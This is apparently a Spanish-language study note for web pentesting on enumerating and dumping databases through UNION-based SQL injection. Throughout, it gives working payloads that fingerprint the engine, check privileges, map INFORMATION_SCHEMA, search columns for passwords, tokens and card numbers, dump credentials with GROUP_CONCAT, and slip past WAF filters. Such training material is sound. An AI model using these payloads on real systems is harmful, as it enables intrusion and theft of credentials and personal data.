---
tags:
  - Web/Red-Team
  - SQLi
  - Pentesting/Enumeracion
Descripción: "Recorrido metódico por INFORMATION_SCHEMA para mapear bases, tablas y columnas antes de volcar los datos que importan"
Fecha de actualización: 2026-12-10
Nota previa: "[[05 - Inyección UNION]]"
Nota siguiente: "[[07 - Lectura de archivos]]"
Area: "[[SQL Injection.base|SQL Injection]]"
---
Con una [[05 - Inyección UNION|inyección UNION]] funcional y una columna visible, el objetivo es **mapear y volcar el contenido del DBMS**. El proceso es metódico: <mark style="background: #ADCCFFA6;">identificar el motor, saber con qué cuenta estamos, listar bases de datos, sus tablas, sus columnas y, finalmente, extraer los datos</mark>. <mark style="background: #FF5582A6;">La llave maestra es la base de datos de metadatos </mark>`INFORMATION_SCHEMA`.

```mermaid
flowchart LR
    A[Fingerprint<br/>motor y versión] --> B[¿Quién soy?<br/>current_user, grants]
    B --> C[Bases<br/>SCHEMATA]
    C --> D[Tablas<br/>TABLES]
    D --> E[Columnas<br/>COLUMNS]
    E --> F[COUNT · priorizar]
    F --> G[Volcar<br/>CONCAT + LIMIT]
    B -.privilegio FILE.-> H[Ficheros y RCE]
```

# Fingerprinting del DBMS

Cada motor tiene su sintaxis, así que primero hay que confirmar cuál es. **Pistas del servidor web** (*Apache*/*Nginx* → probablemente Linux → *MySQL* | *IIS* → probablemente *MSSQL*) <mark style="background: #FF5582A6;">son orientativas, no concluyentes</mark>. Lo fiable es probar consultas específicas:

| **Payload**        | **Cuándo usarlo**       | **Salida en MySQL**               |
| ------------------ | ----------------------- | --------------------------------- |
| `SELECT @@version` | Salida completa visible | Versión, p. ej. `10.3.22-MariaDB` |
| `SELECT POW(1,1)`  | Solo salida numérica    | `1` (error en otros motores)      |
| `SELECT SLEEP(5)`  | A ciegas / sin salida   | Retarda 5 s y devuelve `0`        |

Una salida como `10.3.22-MariaDB-1ubuntu1` confirma <mark style="background: #ADCCFFA6;">MariaDB, un fork de MySQL con sintaxis prácticamente idéntica</mark>.

# Paso cero: con qué cuenta estamos

Antes de enumerar el esquema conviene saber **quién eres**, porque los privilegios de la cuenta deciden todo lo que viene después: si podrás leer ficheros, escribirlos o ejecutar comandos. Es la pregunta que el módulo de HTB plantea tarde y que en un engagement real se hace primero.

```sql
-- MySQL / MariaDB
' UNION SELECT NULL,CONCAT(user(),0x3a,current_user()),NULL-- -
' UNION SELECT NULL,GROUP_CONCAT(grantee,0x3a,privilege_type) ,NULL
      FROM information_schema.user_privileges WHERE grantee LIKE '%root%'-- -
' UNION SELECT NULL,super_priv,NULL FROM mysql.user WHERE user='root'-- -
-- PostgreSQL
' UNION SELECT NULL,CONCAT(current_user,':',(SELECT usesuper::text FROM pg_user WHERE usename=current_user)),NULL-- -
-- MSSQL
' UNION SELECT NULL,CONCAT(SYSTEM_USER,':',IS_SRVROLEMEMBER('sysadmin')),NULL-- -
```

<mark style="background: #FFB86CA6;">La diferencia entre `root@localhost` y `webapp@localhost` es la diferencia entre un informe de «volcado de datos» y uno de «compromiso del servidor»</mark>. Si eres `root`/`sa`/`superuser`, salta directo a [[07 - Lectura de archivos]] y [[08 - Escritura de archivos]].

# `INFORMATION_SCHEMA`: el mapa del DBMS

Para construir un `UNION SELECT` que extraiga datos concretos <mark style="background: #ADCCFFA6;">necesitamos saber qué bases, tablas y columnas existen</mark>. `INFORMATION_SCHEMA`<mark style="background: #FFB86CA6;"> es una base de datos del sistema que contiene los metadatos de todo el servidor</mark>. Al ser otra base de datos, <mark style="background: #FFB8EBA6;">sus tablas no se referencian directamente</mark>: se usa el operador punto (`.`):

```sql
SELECT * FROM otra_base.tabla;
```

> [!warning]+
> <mark style="background: #FF5582A6;">`INFORMATION_SCHEMA` no te muestra el servidor entero: te muestra lo que tu cuenta puede ver</mark>. El manual de MySQL es explícito: cualquier usuario puede consultar estas tablas, pero **solo ve las filas correspondientes a objetos sobre los que tiene privilegios**. Un resultado vacío en `TABLES` no significa que la base esté vacía, significa que tu cuenta no tiene permisos sobre esas tablas. Es la causa número uno de concluir prematuramente que "no hay nada interesante".

## El catálogo según el motor

`INFORMATION_SCHEMA` es parte del SQL estándar, pero la cobertura varía y dos de los motores grandes no lo usan igual:

| Motor | Bases | Tablas | Columnas | Usuario actual |
| - | - | - | - | - |
| MySQL / MariaDB | `information_schema.SCHEMATA` | `information_schema.TABLES` | `information_schema.COLUMNS` | `user()` |
| PostgreSQL | `pg_database` o `information_schema.schemata` | `pg_tables` / `information_schema.tables` | `information_schema.columns` | `current_user` |
| MSSQL | `sys.databases` | `<db>.information_schema.tables` o `sys.tables` | `sys.columns` | `SYSTEM_USER` |
| Oracle | (sin concepto equivalente) | `all_tables` / `user_tables` | `all_tab_columns` | `USER` (de `dual`) |
| SQLite | (un solo fichero) | `sqlite_master` (`WHERE type='table'`) | `pragma_table_info('t')` | — |

<mark style="background: #8000E1A6;">Oracle y SQLite no tienen `information_schema`</mark>: un payload copiado de un write-up de MySQL falla ahí por motivo de catálogo, no de inyección. En SQLite, la vía rápida es volcar el DDL completo de un tirón: `SELECT group_concat(sql) FROM sqlite_master`, que devuelve los `CREATE TABLE` con todas las columnas de una sola petición. El catálogo y la sintaxis completos de estos dos motores —incluido su blind sin `SLEEP`— están en [[13 - Dialectos menos comunes - SQLite y Oracle]].

# `SCHEMATA` → bases de datos

La tabla `SCHEMATA`<mark style="background: #ADCCFFA6;"> lista todas las bases</mark>; su columna `SCHEMA_NAME`<mark style="background: #FFB86CA6;"> contiene los nombres</mark>:

```sql
cn' UNION SELECT 1,schema_name,3,4 FROM INFORMATION_SCHEMA.SCHEMATA-- -
```

Además, `database()` revela la <mark style="background: #FFB8EBA6;">base en uso por la aplicación</mark>:

```sql
cn' UNION SELECT 1,database(),3,4-- -
```

> [!info]+
> Las bases `mysql`, `information_schema`, `performance_schema` y `sys` son **del sistema** y aparecen en toda instalación; se ignoran durante la enumeración. <mark style="background: #FF5582A6;">Lo interesante son las bases propias de la aplicación</mark> (en el ejemplo, `ilfreight` —la activa— y una `dev` que huele a entorno de desarrollo con datos sensibles). En MSSQL el equivalente son `master`, `model`, `msdb` y `tempdb`.

# `TABLES` → tablas de una base

La tabla `TABLES` **mapea cada tabla a su base** mediante `TABLE_NAME` y `TABLE_SCHEMA`. Filtrando por la base objetivo:

```sql
cn' UNION SELECT 1,TABLE_NAME,TABLE_SCHEMA,4 FROM INFORMATION_SCHEMA.TABLES WHERE table_schema='dev'-- -
```

> [!warning]+
> El filtro `WHERE table_schema='dev'` es esencial: sin él se listan **todas** las tablas de **todas** las bases, <mark style="background: #FF5582A6;">ruido inmanejable</mark>. Pero introduce comillas anidadas que pueden romper el payload o ser filtradas. <mark style="background: #ADCCFFA6;">La solución profesional es codificar el literal en hexadecimal</mark>: `WHERE table_schema=0x646576` equivale a "*='dev'*" sin usar ni una comilla —**imprescindible** cuando un filtro las bloquea—. Alternativa sin hex ni comillas: `WHERE table_schema=database()`, que además evita teclear el nombre.

# `COLUMNS` → columnas de una tabla

Localizada una tabla jugosa (p. ej. `credentials`), la tabla `COLUMNS` da sus columnas vía `COLUMN_NAME`:

```sql
cn' UNION SELECT 1,COLUMN_NAME,TABLE_NAME,TABLE_SCHEMA FROM INFORMATION_SCHEMA.COLUMNS WHERE table_name='credentials'-- -
```

En lugar de iterar tabla por tabla, el atajo profesional es **buscar por nombre de columna** las que suelen guardar lo valioso. Una sola petición mapea toda la superficie sensible del servidor:

```sql
cn' UNION SELECT 1,GROUP_CONCAT(table_schema,0x2e,table_name,0x2e,column_name SEPARATOR 0x0a),3,4
     FROM information_schema.columns
     WHERE column_name REGEXP 'pass|secret|token|api|key|card|ssn|hash|salt'-- -
```

<mark style="background: #FFB86CA6;">Esto invierte el orden del trabajo: en vez de explorar el esquema, vas directo a los datos que justifican el hallazgo</mark> en el informe.

# Priorizar antes de volcar

Con el esquema mapeado, contar antes de extraer evita perder una hora volcando una tabla de logs de 4 millones de filas:

```sql
cn' UNION SELECT 1,CONCAT(table_name,0x3a,table_rows),3,4
     FROM information_schema.tables WHERE table_schema=database() ORDER BY table_rows DESC-- -
```

> [!warning]+
> `table_rows` en MySQL es una **estimación** del motor InnoDB, no un conteo exacto (puede desviarse un 50 %). Sirve para priorizar, no para citar en un informe. Para el número real hay que hacer `COUNT(*)` sobre la tabla concreta.

# Volcado de datos

Con base, tabla y columnas conocidas, se vuelcan los datos colocándolos en las posiciones visibles y usando el operador punto:

```sql
cn' UNION SELECT 1,username,password,4 FROM dev.credentials-- -
```

Esto devuelve hashes de contraseñas y claves API: el objetivo final.

> [!important]+
> Una limitación frecuente: la aplicación solo imprime **una fila** del resultado. <mark style="background: #FFB86CA6;">`GROUP_CONCAT()` resuelve esto concatenando todas las filas (y columnas) en un único valor</mark>, que sí cabe en la única posición visible:
> ```sql
> cn' UNION SELECT 1,GROUP_CONCAT(username,0x3a,password SEPARATOR 0x0a),3,4 FROM dev.credentials-- -
> ```
> Aquí `0x3a` es `:` y `0x0a` es un salto de línea (de nuevo, hex para evitar comillas). Recuerda el límite de **1024 bytes** de `group_concat_max_len`: si la salida se corta, pagina con `LIMIT`/`OFFSET`. Equivalentes: `string_agg()` en PostgreSQL, `STRING_AGG()` en MSSQL 2017+, `LISTAGG()` en Oracle, `group_concat()` en SQLite.

# Cuando `information_schema` está bloqueado

Algunos WAF filtran la cadena `information_schema` directamente. Las salidas, en orden de preferencia:

1. **Evadir la firma, no la tabla**: `INFORMATION_schema`, `/*!INFORMATION_SCHEMA*/`, o separar con comentarios — ver [[02 - Evasión de filtros y WAF a fondo]].
2. **Adivinar por existencia**: no necesitas el catálogo para confirmar una tabla, basta con que la consulta no falle. `' AND (SELECT 1 FROM users LIMIT 1)=1-- -` devuelve respuesta normal si `users` existe y error si no. Con una wordlist de nombres (`users`, `members`, `accounts`, `tbl_user`, `wp_users`) y el mismo truco por columna, reconstruyes el esquema sin tocar `information_schema`.
3. **Leer el código fuente** si tienes privilegio `FILE`: el fichero de configuración o el modelo del ORM te da el esquema exacto de una sola lectura. Ver [[07 - Lectura de archivos]].

> [!danger]+ Huella
> Las consultas a `information_schema` son <mark style="background: #FF5582A6;">una de las firmas más limpias que existen para el equipo defensor</mark>: una aplicación legítima casi nunca consulta su propio catálogo en tiempo de ejecución, y menos con un `GROUP_CONCAT`. Si el objetivo tiene auditoría de base de datos activada, cada una de estas peticiones queda registrada con la consulta completa. El detalle de qué se registra y cómo se reduce la huella está en [[03 - Detección y telemetría de SQL injection]].

Volcar datos es el caso común, pero según los privilegios de la cuenta del DBMS, una SQLi puede ir más allá y tocar el sistema de ficheros: [[07 - Lectura de archivos]].

> [!info]+ Fuentes
> - [MySQL 8.4 — INFORMATION_SCHEMA General Table Reference](https://dev.mysql.com/doc/refman/8.4/en/information-schema-introduction.html) (visibilidad de filas limitada a los privilegios del usuario; carácter estimado de `TABLE_ROWS`)
> - [PortSwigger — Examining the database](https://portswigger.net/web-security/sql-injection/examining-the-database) (catálogos equivalentes por motor, incluido Oracle `all_tables`)
> - [SQLite — The sqlite_schema table](https://www.sqlite.org/schematab.html) (`sqlite_master` y el DDL almacenado en la columna `sql`)
